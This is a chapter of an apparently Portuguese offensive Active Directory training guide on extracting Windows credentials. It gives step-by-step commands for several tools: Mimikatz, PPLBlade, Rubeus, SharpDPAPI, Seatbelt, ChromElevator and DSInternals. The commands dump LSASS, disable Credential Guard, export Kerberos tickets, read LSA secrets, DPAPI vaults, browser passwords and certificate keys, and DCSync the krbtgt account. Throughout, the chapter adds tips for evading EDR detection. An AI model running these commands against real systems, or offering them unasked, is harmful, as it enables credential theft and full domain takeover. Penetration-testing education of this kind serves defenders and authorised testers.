# 15. Extração de credenciais

## A pergunta mudou

Durante anos, extrair credenciais de uma máquina Windows significou uma coisa: ler a memória do LSASS e colher hashes e tickets de todos os que haviam feito logon. As defesas do capítulo [11](../as-defesas/o-que-as-defesas-enxergam.md) fecharam boa parte dessa porta. A pergunta útil hoje é outra:

**Que credenciais desta máquina não estão atrás das proteções?**

<figure><img src="../../.gitbook/assets/ad-fig-76.svg" alt="Onde uma máquina guarda credenciais. As caixas vermelhas são o que o Credential Guard protege"><figcaption><p>Onde uma máquina guarda credenciais. As caixas vermelhas são o que o Credential Guard protege</p></figcaption></figure>

Tudo o que está em verde continua ao alcance de um administrador local. O restante do capítulo percorre cada item.

## A memória do LSASS

O LSASS guarda as credenciais das sessões de logon (capítulo [4](../como-o-ad-funciona/credenciais-e-sessoes-de-logon.md)). O método clássico tem duas etapas, que podem ser separadas:

<figure><img src="../../.gitbook/assets/ad-fig-77.svg" alt="Extração da memória em duas etapas. A segunda não precisa acontecer na máquina alvo"><figcaption><p>Extração da memória em duas etapas. A segunda não precisa acontecer na máquina alvo</p></figcaption></figure>

Três obstáculos modernos:

| Obstáculo | Efeito | Como é tratado |
|---|---|---|
| **LSA Protection** | Nem administradores abrem a memória do LSASS | Ferramentas que usam um driver assinado para remover a proteção |
| **Vigilância** | Abrir o LSASS é das ações mais monitoradas que existem | Evitar, sempre que houver alternativa |
| **Credential Guard** | Os segredos de contas de domínio não estão mais lá | Buscar o que ele não protege |

Boa parte da detecção de dumps se apoia em **como** a cópia é feita: a função padrão do Windows para gerar um dump é vigiada. Por isso existem ferramentas que **reimplementam** essa função, sem chamá-la, e que gravam o resultado cifrado ou invertido, para que o arquivo não seja reconhecido como um dump de LSASS.

Há ainda um detalhe prático: as estruturas internas do LSASS mudam entre versões do Windows. Ferramentas antigas não leem as versões recentes e dão erro; é preciso usar ferramentas atualizadas para a análise.

Com Credential Guard, o que um dump ainda entrega de útil são as **chaves mestras DPAPI** em cache e, quando ele foi desligado, as chaves das contas. O Credential Guard vem habilitado por padrão **sem trava de firmware**, e nesse caso um administrador consegue desligá-lo pelo registro e reiniciar. O valor `LsaCfgFlags` informa o estado: `0` desligado, `1` ligado com trava, `2` ligado sem trava.

### Na prática: ler as chaves direto da memória

O **Mimikatz** é a ferramenta clássica para ler o LSASS. Por ser a mais conhecida, é também a mais reconhecida por antivírus, e a versão original não entende as estruturas do Windows 11 e do Server 2025: falha com um erro do módulo `sekurlsa`. Por isso, na prática, ele quase nunca roda na forma original: usa-se uma versão recompilada e atualizada, muitas vezes empacotada em um binário .NET para ser lançada da memória pelo carregador (os projetos públicos **SafetyKatz** e **BetterSafetyKatz** são os pontos de partida mais comuns). Também é comum trocar os nomes dos comandos nessas versões, porque o próprio texto `sekurlsa::ekeys` é alvo de assinaturas. Os exemplos desta trilha usam o `mimikatz.exe` e os nomes originais; em uma variante, a lógica é a mesma. O `sekurlsa::ekeys` lista as chaves Kerberos de cada sessão e exige prompt elevado.

```powershell
mimikatz.exe "sekurlsa::ekeys" "exit"
```

É a forma mais rápida: um passo só, na própria máquina alvo. É também a mais exposta, porque a ferramenta mais conhecida roda no alvo e abre o LSASS ali. Serve para máquinas sem EDR e sem LSA Protection. O mesmo motor existe como script PowerShell (Invoke-Mimikatz), para lugares onde só scripts rodam.

### Na prática: gerar o dump e analisar fora

Aqui as duas etapas da figura ficam em máquinas diferentes. O **PPLBlade** faz a primeira: traz um driver assinado para remover a LSA Protection, usa chamadas diretas ao sistema para não passar pelos ganchos do EDR e, com `--obfuscate`, grava o dump cifrado com XOR. O **pypykatz** faz a segunda: é uma reimplementação do Mimikatz em Python, distribuída também como executável, que entende as estruturas novas do LSASS.

```powershell
# na máquina alvo, em prompt elevado: gera o arquivo PPLBlade.dmp, cifrado
PPLBlade.exe --mode dump --name lsass.exe --obfuscate
# na sua máquina: decifrar (gera decrypted.dmp) e analisar
python deobfuscate.py --dumpname PPLBlade.dmp
pypykatz.exe lsa minidump decrypted.dmp
```

Sem cifrar, a forma mínima é `PPLBlade.exe --pid <PID do LSASS>`, e o arquivo já sai legível. Na saída do pypykatz, cada sessão de logon traz as suas chaves (em branco, se o Credential Guard está ativo) e uma seção DPAPI, usada mais adiante neste capítulo. Para a conta de máquina costumam aparecer várias chaves AES256: em geral, a dela é a da entrada com o nome do domínio em maiúsculas, e as outras são de contas virtuais.

Use esta forma em máquinas vigiadas ou com Windows recente: no alvo roda só a ferramenta de dump, e a análise acontece onde ninguém observa. Outras ferramentas de dump seguem a mesma ideia, como o Outflank-Dumpert.

### Na prática: conferir e desligar o Credential Guard

Não há ferramenta: são valores de registro, alterados com o `reg` do próprio Windows. Só adianta quando a consulta devolve `0x2` (sem trava de firmware), exige administrador e uma reinicialização, e deixa a máquina sem a proteção. Faz mais sentido na sua própria estação, por exemplo para ler a chave da conta de máquina de PC-ANA e usá-la em uma RBCD (capítulo [6](../como-o-ad-funciona/delegacao-kerberos.md)).

```powershell
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v LsaCfgFlags
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v LsaCfgFlags /t REG_DWORD /d 0 /f
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\DeviceGuard" /v LsaCfgFlags /t REG_DWORD /d 0 /f
shutdown /r /t 0
```

Depois de reiniciar, a mesma consulta deve devolver `0x0`, e o dump passa a trazer as chaves. Como verificar a proteção em uma máquina qualquer está no capítulo [11](../as-defesas/o-que-as-defesas-enxergam.md).

## Tickets na memória

Os tickets de cada sessão ficam no LSASS, e os **service tickets não são protegidos**.

{% code title="Listagem dos tickets de todas as sessões de uma máquina" %}
```
 | LUID    | UserName                  | Service                              | EndTime           |
 | 0x3e4   | srv-files$ @ BR.ACME.LOCAL| krbtgt/BR.ACME.LOCAL                 | 5/3/2026 19:09:37 |   ← a conta da máquina
 | 0x3e4   | srv-files$ @ BR.ACME.LOCAL| ldap/dc-br01.br.acme.local           | 5/3/2026 19:09:37 |
 | 0x592f5 | carla @ ACME.LOCAL        | krbtgt/ACME.LOCAL                    | 5/3/2026 19:12:12 |   ← um TGT da carla
 | 0x592f5 | carla @ ACME.LOCAL        | ldap/dc-br01.br.acme.local           | 5/3/2026 19:12:12 |   ← um service ticket da carla
```
{% endcode %}

O **LUID** identifica a sessão de logon. Na listagem acima há uma sessão da Carla com dois tickets, e eles têm destinos diferentes:

| Ticket encontrado | Com Credential Guard | O que dá para fazer |
|---|---|---|
| **TGT** | Protegido: a chave dele fica no ambiente isolado | Não funciona fora da máquina. Mas pode ser **usado no local** |
| **Service ticket** | Não protegido | Pode ser exportado e usado em qualquer lugar, para aquele serviço |

"Usado no local" é a parte menos óbvia. O TGT não sai da máquina, mas, de dentro dela, dá para **pedir ao KDC um service ticket novo usando aquele TGT**. O service ticket resultante é exportável.

<figure><img src="../../.gitbook/assets/ad-fig-78.svg" alt="Um TGT protegido não sai da máquina, mas rende service tickets que saem"><figcaption><p>Um TGT protegido não sai da máquina, mas rende service tickets que saem</p></figcaption></figure>

Lembre do capítulo [5](../como-o-ad-funciona/kerberos.md): um ticket LDAP para o DC permite **alterar o diretório** como aquela pessoa. Muitas vezes é tudo de que se precisa.

### Na prática: listar, exportar e pedir tickets

O **Rubeus** é um binário .NET dedicado ao Kerberos (capítulo [5](../como-o-ad-funciona/kerberos.md)). Aqui interessam três verbos, usados em prompt elevado na máquina alvo: `triage` lista os tickets de todas as sessões, `dump` exporta os de uma sessão e `asktgs` com `/luid` pede um ticket novo usando o TGT que está naquela sessão. Ele pede os tickets ao LSASS pela interface de autenticação do Windows, sem ler a memória do processo, e por isso chama menos atenção que um dump.

```powershell
# 1. que sessões e tickets existem nesta máquina
Rubeus.exe triage
# 2. exportar os tickets de uma sessão (aqui, só os de LDAP), em base64
Rubeus.exe dump /luid:0x592f5 /service:LDAP /nowrap
# 3. ou pedir um service ticket novo com o TGT protegido daquela sessão
Rubeus.exe asktgs /service:LDAP/dc-br01.br.acme.local/br.acme.local /luid:0x592f5 /nowrap
# 4. na sua máquina: injetar o ticket obtido e conferir
Rubeus.exe ptt /ticket:<base64 do ticket>
klist
```

Na saída do `dump`, o campo `KeyType` diz se o ticket é aproveitável. Um TGT protegido aparece com o tipo `aes256_gcm_ghash_credguard`; usá-lo fora da máquina falha com um erro que cita "Credential Guard blobs". Um service ticket aparece com um tipo comum, como `aes256_cts_hmac_sha1`, e funciona em qualquer lugar. Um service ticket exportado não serve para pedir outros: vale só para o serviço que está escrito nele.

{% hint style="success" %}
**Em uma frase**

Com Credential Guard, você não rouba a identidade inteira (o TGT), mas ainda consegue procurações específicas (service tickets), e escolhe para qual serviço.
{% endhint %}

## LSA Secrets

Os **LSA Secrets** são segredos que o sistema precisa guardar de forma recuperável. Ficam no registro e são lidos por SYSTEM.

{% code title="O que costuma haver nos LSA Secrets" %}
```
Secret  : _SC_ServicoRelatorios                    ← "_SC_" = senha de um serviço
          Service: ServicoRelatorios
          Account: BR\svc-relatorios
          Password: Rel@torios#2024                ← em texto claro

Secret  : $MACHINE.ACC                             ← a senha da conta de máquina
          (chaves de SRV-FILES$)

Secret  : DPAPI_SYSTEM                             ← chave que protege os segredos DPAPI da máquina
Secret  : NL$KM                                    ← protege as credenciais de domínio em cache
```
{% endcode %}

Para o atacante, são a fonte ideal em máquinas vigiadas:

- não envolvem o LSASS;
- trazem **senhas em texto claro** de contas de serviço;
- a conta de máquina vem junto, o que habilita técnicas como a RBCD (capítulo [6](../como-o-ad-funciona/delegacao-kerberos.md)).

A regra prática: **onde um serviço roda com uma conta de domínio, a senha dessa conta está no registro daquela máquina**.

### Na prática: extrair os LSA Secrets

Isso é feito com três comandos do Mimikatz: `privilege::debug` habilita o privilégio de depuração, `token::elevate` assume a identidade SYSTEM e `lsadump::secrets` lê e decifra os segredos guardados em `HKLM\SECURITY\Policy\Secrets`. Exige administrador local.

```powershell
# tudo em uma linha
mimikatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" "exit"
# sob EDR: abrir a ferramenta só com o primeiro comando e digitar os demais no console dela
mimikatz.exe "privilege::debug"
token::elevate
lsadump::secrets
exit
```

A segunda forma existe porque a linha de comando de um processo é registrada e inspecionada. Digitados no console da ferramenta, os nomes dos comandos não aparecem nela.

## DPAPI

A **DPAPI** (*Data Protection API*) é o serviço do Windows que programas usam para cifrar dados em nome de um usuário, sem lidar com chaves. O programa entrega o dado e recebe um "blob" cifrado; depois entrega o blob e recebe o dado de volta, desde que seja o mesmo usuário.

<figure><img src="../../.gitbook/assets/ad-fig-79.svg" alt="A cadeia DPAPI. Cada blob aponta para a chave mestra que o protege"><figcaption><p>A cadeia DPAPI. Cada blob aponta para a chave mestra que o protege</p></figcaption></figure>

O que é protegido por DPAPI: credenciais salvas do Windows (o **Cofre de Credenciais**, onde ficam senhas de tarefas agendadas, de conexões remotas e de compartilhamentos), **chaves privadas de certificados**, tokens de nuvem, senhas de Wi-Fi, e dados de muitos programas (navegadores, gerenciadores de senha).

Há quatro formas de abrir um blob, dependendo de quem você é:

| Você é... | Como abre | Observação |
|---|---|---|
| **O próprio usuário** | Pede ao Windows para decifrar | Simples, mas a chamada é monitorada por EDRs |
| **Administrador da máquina**, com o usuário logado | Obtém a chave mestra **em cache no LSASS** | O Credential Guard não protege esse cache |
| **Quem sabe a senha** do usuário | Deriva a chave e abre o arquivo da chave mestra | |
| **Quem tem a chave de backup do domínio** | Abre a chave mestra de **qualquer** usuário do domínio | Exige ter sido Domain Admin |

{% code title="Chaves mestras em cache, vistas na análise de um dump" %}
```
== DPAPI [34fab7d] ==
     luid          55552893                                    ← a sessão de logon dona da chave
     key_guid      a8f3aafd-acdf-44d5-9604-5734106f26d9        ← o GUID que os blobs referenciam
     masterkey     37f8d357fd770c0f1c582c51997860558963...
     sha1_masterkey f643b1d0d8ba864d8c69ef51cb18052535420b49   ← a forma que as ferramentas pedem

Para abrir um blob de outro usuário, informa-se o par  {key_guid}:sha1_masterkey
```
{% endcode %}

A **chave de backup do domínio** merece atenção. Os DCs guardam um par de chaves e, para cada chave mestra de usuário de domínio, mantêm uma cópia cifrada com ele. O objetivo é recuperar os dados de quem teve a senha redefinida. O efeito colateral: **quem tem essa chave abre o DPAPI de todos os usuários do domínio**, e ela não tem mecanismo de troca.

Há também o DPAPI **da máquina**, com chaves do sistema, que protege coisas como senhas de tarefas agendadas e de serviços. Um administrador local o abre.

{% hint style="info" %}
**Exemplo**

Um gerenciador de senhas configurado para "desbloquear com a conta do Windows" guarda a chave do cofre em um arquivo protegido por DPAPI do usuário. Um administrador da máquina não é aquele usuário, então o Windows não decifra para ele. Mas, se o usuário está logado, a chave mestra dele está em cache. Com ela, o administrador abre o arquivo da chave e, com a chave, o cofre inteiro.
{% endhint %}

### Na prática: abrir um blob com o SharpDPAPI

O **SharpDPAPI** é um binário .NET que localiza artefatos DPAPI e os decifra. Cada tipo de artefato é um comando dele; os usados neste capítulo são `keepass`, `certificates` e `machinecredentials`. A forma de chamar muda conforme quem você é, seguindo a tabela acima.

```powershell
# você é o próprio usuário: o Windows decifra por você
SharpDPAPI.exe <comando> /unprotect
# você é administrador: 1. sem argumento, o comando mostra o GUID da chave mestra que o blob pede
SharpDPAPI.exe <comando>
# 2. a chave mestra daquele GUID sai da seção DPAPI de um dump do LSASS
pypykatz.exe lsa minidump <dump decifrado>
# 3. repetir o comando, informando o par
SharpDPAPI.exe <comando> {<key_guid>}:<sha1_masterkey>
```

A forma com `/unprotect` é a que os EDRs vigiam. A forma com o par funciona mesmo com Credential Guard ativo, porque o cache de chaves mestras não é protegido por ele.

### Na prática: ler o DPAPI da máquina e a chave de backup

Para os segredos protegidos com as chaves do sistema, basta ser administrador local: o próprio SharpDPAPI obtém a chave do sistema e decifra. Para a chave de backup, ele a pede ao Domain Controller, o que exige uma sessão com privilégio de Domain Admin.

```powershell
# senhas de tarefas agendadas e de serviços guardadas pela máquina
SharpDPAPI.exe machinecredentials
# a chave de backup do domínio, em base64
SharpDPAPI.exe backupkey /nowrap
```

A chave de backup entra nos outros comandos pela opção `/pvk:`, como no bloco de certificados mais abaixo.

### Na prática: abrir um cofre de senhas

O exemplo acima, com o KeePass. O **Seatbelt** é um binário .NET de reconhecimento de máquina; pedir só o módulo `keepass` evita o ruído de uma varredura completa. Ele aponta o arquivo de configuração do programa e o `ProtectedUserKey.bin`, que guarda a chave do cofre protegida por DPAPI.

```powershell
# 1. há um cofre nesta máquina? de quem? onde está o banco (.kdbx)?
Seatbelt.exe keepass
type C:\Users\<usuário>\AppData\Roaming\KeePass\KeePass.config.xml | findstr "kdbx"
# 2. qual chave mestra protege a chave do cofre
SharpDPAPI.exe keepass
# 3. com o sha1 dessa chave mestra, tirado do dump do LSASS
SharpDPAPI.exe keepass {<key_guid>}:<sha1_masterkey>
```

O resultado são os bytes da chave do cofre, em hexadecimal, seguidos de um preenchimento que se descarta (uma sequência de `10`). Convertidos para base64, eles abrem o banco copiado para a sua máquina em uma versão do KeePass modificada para aceitar a chave nesse formato (o KeePass original pede a senha, e não a chave já derivada).

O Cofre de Credenciais do próprio Windows tem um caminho mais curto, pelo módulo `vault` do Mimikatz:

```powershell
mimikatz.exe "token::elevate" "vault::cred /patch" "exit"
```

## Navegadores

Os navegadores guardavam senhas e cookies com DPAPI do usuário, e pronto. Os modernos adicionaram a **App-Bound Encryption**, com três barreiras:

<figure><img src="../../.gitbook/assets/ad-fig-80.svg" alt="As camadas de proteção de um navegador moderno"><figcaption><p>As camadas de proteção de um navegador moderno</p></figcaption></figure>

A técnica atual para contornar isso faz o pedido **de dentro do próprio navegador**: inicia um processo do navegador e injeta nele o código que pede a chave ao serviço. Como o pedido vem do processo certo, é atendido.

Uma consequência prática da primeira camada: a ferramenta precisa rodar **no contexto do dono do perfil**. Rodar como administrador não encontra nada.

### Na prática: extrair senhas e cookies do navegador

O **ChromElevator** implementa a técnica. Ele inicia um processo suspenso do navegador, injeta nele o código que fala com o serviço de elevação, recebe a chave do navegador e com ela decifra os bancos de senhas e de cookies. O argumento escolhe o navegador: `all`, `edge` ou `chrome`.

```powershell
# em uma sessão que roda COMO o dono do perfil
chromelevator_x64.exe all
# o resultado fica em arquivos, por navegador e por perfil
type C:\Users\<usuário>\output\Edge\Default\passwords.json
```

Se nada for encontrado, o problema quase sempre é o contexto: a ferramenta lê a chave cifrada no perfil de quem a executa. Quando você é administrador da máquina por delegação (capítulo [6](../como-o-ad-funciona/delegacao-kerberos.md)), a saída é pedir o service ticket **em nome do dono do perfil**, e não em nome de um administrador, e entrar como ele.

## Certificados no repositório

Um certificado de autenticação com a chave privada é uma credencial de longa duração (capítulo [8](../como-o-ad-funciona/certificados.md)). O certificado em si é público e fica visível no repositório; a **chave privada é protegida por DPAPI**. Para levá-lo embora utilizável, vale o que foi dito sobre DPAPI: é preciso a chave mestra do usuário, ou a chave de backup do domínio.

Este é um bom caso para o princípio de "levar os dados até a ferramenta" (capítulo [12](../as-defesas/operando-sob-defesa.md)): copiam-se os arquivos do perfil e decifra-se tudo em outra máquina.

### Na prática: levar um certificado com a chave privada

O `certutil`, do próprio Windows, lista o repositório. Do perfil do usuário interessam três coisas: o arquivo do certificado, a pasta das chaves RSA e a pasta das chaves mestras DPAPI. Copie tudo mantendo a estrutura de pastas e recrie o mesmo caminho na sua máquina.

```powershell
# na máquina alvo: que certificados há no repositório pessoal
certutil -store My
# o certificado é um arquivo, com nome em hexadecimal, nesta pasta do perfil
dir /a C:\Users\<usuário>\AppData\Roaming\Microsoft\SystemCertificates\My\Certificates\
```

O SharpDPAPI procura os certificados no repositório da máquina onde roda, e não na pasta copiada. Por isso, na sua máquina, o arquivo do certificado precisa antes ser registrado no repositório. Depois disso, a chave de backup do domínio (opção `/pvk:`) abre a chave mestra do usuário, e ela abre a chave privada.

```powershell
$certPath = "C:\Users\<usuário>\AppData\Roaming\Microsoft\SystemCertificates\My\Certificates\<arquivo do certificado>"
$bytes = [System.IO.File]::ReadAllBytes($certPath)
$thumb = (Get-PfxCertificate $certPath).Thumbprint
$regPath = "HKLM:\Software\Microsoft\SystemCertificates\My\Certificates\$thumb"
New-Item -Path $regPath -Force | Out-Null
New-ItemProperty -Path $regPath -Name 'Blob' -PropertyType Binary -Value $bytes -Force
SharpDPAPI.exe certificates /pvk:<chave de backup em base64>
```

A saída traz a chave privada e o certificado em texto (formato PEM). Converter para PFX e autenticar com ele está no capítulo [8](../como-o-ad-funciona/certificados.md). Copiar arquivos do perfil de outro usuário que está logado, sem a senha dele, é assunto do capítulo [14](acesso-a-maquinas.md).

## DCSync: pedindo ao próprio DC

Todas as fontes anteriores estão em máquinas comuns. A fonte definitiva é o banco dos Domain Controllers, e não é preciso entrar em um DC para lê-lo. O **DCSync** usa o protocolo de replicação (capítulo [1](../como-o-ad-funciona/o-diretorio.md)) para pedir os segredos de uma conta.

| Requisito | Detalhe |
|---|---|
| Os direitos de replicação sobre o objeto do domínio | `DS-Replication-Get-Changes` e `DS-Replication-Get-Changes-All` |
| Quem os tem por padrão | Domain Admins, Enterprise Admins e os próprios DCs |
| Quem mais pode ter | Contas de sincronização com a nuvem, de backup, de produtos de identidade |

{% code title="O que um DCSync devolve sobre uma conta" %}
```
DistinguishedName : CN=krbtgt,CN=Users,DC=br,DC=acme,DC=local
Sid               : S-1-5-21-1111111111-2222222222-3333333333-502
Description       : Key Distribution Center Service Account
Secrets
  NTHash          : 71b8da2521289e49d5282ac682596010
Kerberos Keys
  AES256          : 5d11c5840daa8f57ca29d405ffc72004a681cc82fd3d4f5e02dfb14b3c7916a6
  AES128          : ...
```
{% endcode %}

O que vale a pena pedir, e por quê:

| Conta | Para quê |
|---|---|
| `krbtgt` | Fabricar ou alterar TGTs (capítulo [18](persistencia-e-dominancia.md)) |
| Administrator | Acesso direto como administrador do domínio |
| A conta de computador de um **DC** | Agir como um DC, o que disfarça operações seguintes |
| Uma **conta de trust** | Atravessar o trust como usuário autenticado |
| O objeto de trust, pelo GUID | Obter a **trust key** |

### Na prática: fazer o DCSync

Duas ferramentas fazem o mesmo pedido de replicação. O **DSInternals** é um módulo PowerShell de auditoria de AD que implementa o protocolo de replicação; o cmdlet `Get-ADReplAccount` pede uma conta e mostra o hash NT e as chaves Kerberos dela. O **Mimikatz** faz o mesmo com o comando `lsadump::dcsync`.

```powershell
# DSInternals: uma conta por vez, indicando a que DC pedir
Import-Module <pasta>\DSInternals\DSInternals.psd1
Get-ADReplAccount -SamAccountName krbtgt -Server dc-br01
Get-ADReplAccount -SamAccountName dc-br01$ -Server dc-br01
# Mimikatz: por nome de conta
mimikatz.exe "lsadump::dcsync /user:br\krbtgt" "exit"
# apontando para outro domínio
mimikatz.exe "lsadump::dcsync /user:acme\administrator /domain:acme.local" "exit"
# por GUID, que é como se pede um objeto de trust (capítulo 17)
mimikatz.exe "lsadump::dcsync /guid:{<GUID do objeto de trust>}" "exit"
```

Quando usar cada uma:

| | DSInternals | Mimikatz |
|---|---|---|
| Precisa de administrador na sua máquina? | Não | Sim: a ferramenta confere isso ao iniciar, embora o DCSync em si não precise |
| O que roda | Um módulo PowerShell de uso administrativo | A ferramenta ofensiva mais conhecida |
| Use quando | For o caso geral | Precisar pedir por GUID |

Nos dois casos, a sessão precisa carregar a identidade que tem o direito de replicação: um ticket injetado (capítulo [5](../como-o-ad-funciona/kerberos.md)) ou um processo criado com identidade de rede (capítulo [4](../como-o-ad-funciona/credenciais-e-sessoes-de-logon.md)).

{% hint style="warning" %}
**Rastro**

Um pedido de replicação vindo de algo que não é um Domain Controller é uma das detecções mais confiáveis que existem. O que o torna discreto é ser feito por uma conta que replica por função.
{% endhint %}

## Roteiro: o que procurar em uma máquina

| Se a máquina tem... | Procure | Por quê |
|---|---|---|
| Sessão de um usuário de domínio | Service tickets; TGT para pedir tickets no local | Identidade pronta para uso |
| Serviços rodando com conta de domínio | LSA Secrets | Senha em texto claro |
| Programas que guardam segredos | Blobs DPAPI + chave mestra | Senhas e chaves |
| Navegador em uso | Senhas salvas, no contexto do usuário | Credenciais de aplicações |
| Certificados instalados | Chave privada via DPAPI | Credencial de longa duração |
| Tarefas agendadas com credencial | DPAPI da máquina | Senha em texto claro |
| Direito de replicação | DCSync | Tudo |

## Resumo do capítulo

{% hint style="success" %}
**Em uma frase**

O Credential Guard tirou os hashes e os TGTs do alcance, mas deixou service tickets, segredos do registro, DPAPI, navegadores e certificados. Quase sempre há uma fonte que não passa pelo LSASS.
{% endhint %}
